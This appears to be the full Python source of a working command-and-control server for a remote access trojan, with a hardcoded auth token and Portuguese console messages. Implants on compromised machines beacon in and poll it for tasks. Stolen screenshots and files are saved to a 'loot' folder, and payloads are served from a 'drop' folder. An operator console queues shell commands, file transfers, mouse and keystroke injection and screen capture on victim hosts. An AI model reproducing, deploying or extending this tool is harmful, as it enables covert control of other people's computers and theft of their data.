#!/usr/bin/env python3
import base64, json, os, sys, threading, time, uuid
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse, parse_qs

TOKEN = "ulqvgvtobxzyrkizhthmjypvfbfrtzhm"
HOLD = 20
LOOT = "loot"
DROP = "drop"
LOCK = threading.Condition()
SESSIONS = {}

os.makedirs(LOOT, exist_ok=True)
os.makedirs(DROP, exist_ok=True)


def sess(sid):
    with LOCK:
        return SESSIONS.setdefault(sid, {"q": [], "info": {}, "ip": "", "seen": 0, "n": 0})


class H(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, *a):
        pass

    def send_json(self, obj, code=200):
        body = json.dumps(obj).encode()
        self.send_response(code)
        self.send_header("content-type", "application/json")
        self.send_header("content-length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def auth(self):
        if self.headers.get("x-auth") != TOKEN:
            self.send_json({"err": "auth"}, 401)
            return False
        return True

    def body(self):
        n = int(self.headers.get("content-length") or 0)
        return json.loads(self.rfile.read(n) or b"{}")

    def do_POST(self):
        if not self.auth():
            return
        path = urlparse(self.path).path
        try:
            data = self.body()
        except Exception:
            return self.send_json({"err": "json"}, 400)

        if path == "/beacon":
            s = sess(data.get("id", ""))
            with LOCK:
                s["info"] = data.get("info", {})
                s["ip"] = self.headers.get("x-forwarded-for", self.client_address[0]).split(",")[0]
                s["seen"] = time.time()
                if not s["n"]:
                    s["n"] = len(SESSIONS)
            return self.send_json({"ok": True, "hold": HOLD})

        if path == "/poll":
            sid = parse_qs(urlparse(self.path).query).get("id", [""])[0]
            s = sess(sid)
            with LOCK:
                s["seen"] = time.time()
                if not s["q"]:
                    LOCK.wait(HOLD)
                out = s["q"][:]
                s["q"].clear()
            return self.send_json({"cmds": out})

        if path == "/result":
            sid = data.get("id", "")
            s = sess(sid)
            with LOCK:
                s["seen"] = time.time()
            res = data.get("res", {})
            info = s["info"]
            print(f"\n[{info.get('host','?')}\\{info.get('user','?')}] <- {data.get('cmd')}")
            if res.get("img"):
                fn = os.path.join(LOOT, f"{info.get('host','host')}-{int(time.time())}.jpg")
                open(fn, "wb").write(base64.b64decode(res["img"]))
                print(f"  screenshot: {fn}")
            elif res.get("b64"):
                fn = os.path.join(LOOT, res.get("name", "file.bin"))
                open(fn, "wb").write(base64.b64decode(res["b64"]))
                print(f"  arquivo: {fn}")
            else:
                print(res.get("out", "") or res.get("err", "") or res)
            print("> ", end="", flush=True)
            return self.send_json({"ok": True})

        self.send_json({"err": "rota"}, 404)

    def do_GET(self):
        p = urlparse(self.path).path
        if p.startswith("/dl/"):
            fn = os.path.join(DROP, os.path.basename(p[4:]))
            if os.path.isfile(fn):
                data = open(fn, "rb").read()
                self.send_response(200)
                self.send_header("content-length", str(len(data)))
                self.send_header("content-type", "application/octet-stream")
                self.end_headers()
                return self.wfile.write(data)
        self.send_json({"err": "rota"}, 404)

def push(sid, op, args=None):
    cmd = {"id": uuid.uuid4().hex[:8], "op": op, "args": args or {}}
    s = sess(sid)
    with LOCK:
        s["q"].append(cmd)
        LOCK.notify_all()
    return cmd["id"]


def console():
    cur = None
    while True:
        try:
            line = input("> ").strip()
        except EOFError:
            return
        if not line:
            continue
        if line in ("ls", "list"):
            with LOCK:
                for sid, s in SESSIONS.items():
                    age = int(time.time() - s["seen"])
                    i = s["info"]
                    print(f"  [{s['n']}] {i.get('host')}\\{i.get('user')} {s['ip']} admin={i.get('admin')} {age}s {sid}")
            continue
        if line.startswith("use "):
            arg = line[4:].strip()
            with LOCK:
                for sid, s in SESSIONS.items():
                    if str(s["n"]) == arg or sid == arg:
                        cur = sid
            print("  ok" if cur else "  nao achei")
            continue
        if not cur:
            print("  use <n> primeiro")
            continue
        if line.startswith("screen"):
            push(cur, "screen")
        elif line.startswith("dl "):
            push(cur, "download", {"path": line[3:].strip()})
        elif line.startswith("up "):
            parts = line[3:].split()
            if len(parts) != 2:
                print("  up <arquivo_local> <destino>")
                continue
            b = base64.b64encode(open(parts[0], "rb").read()).decode()
            push(cur, "upload", {"name": os.path.basename(parts[0]), "dest": parts[1], "b64": b})
        elif line.startswith("mouse "):
            _, x, y, *btn = line.split()
            push(cur, "mouse", {"x": int(x), "y": int(y), "button": btn[0] if btn else None})
        elif line.startswith("key "):
            push(cur, "key", {"vk": int(line[4:])})
        elif line.startswith("text "):
            push(cur, "text", {"text": line[5:]})
        else:
            push(cur, "shell", {"cmd": line, "timeout": 120})


if __name__ == "__main__":
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 8080
    srv = ThreadingHTTPServer(("0.0.0.0", port), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    print(f"ouvindo em :{port}")
    console()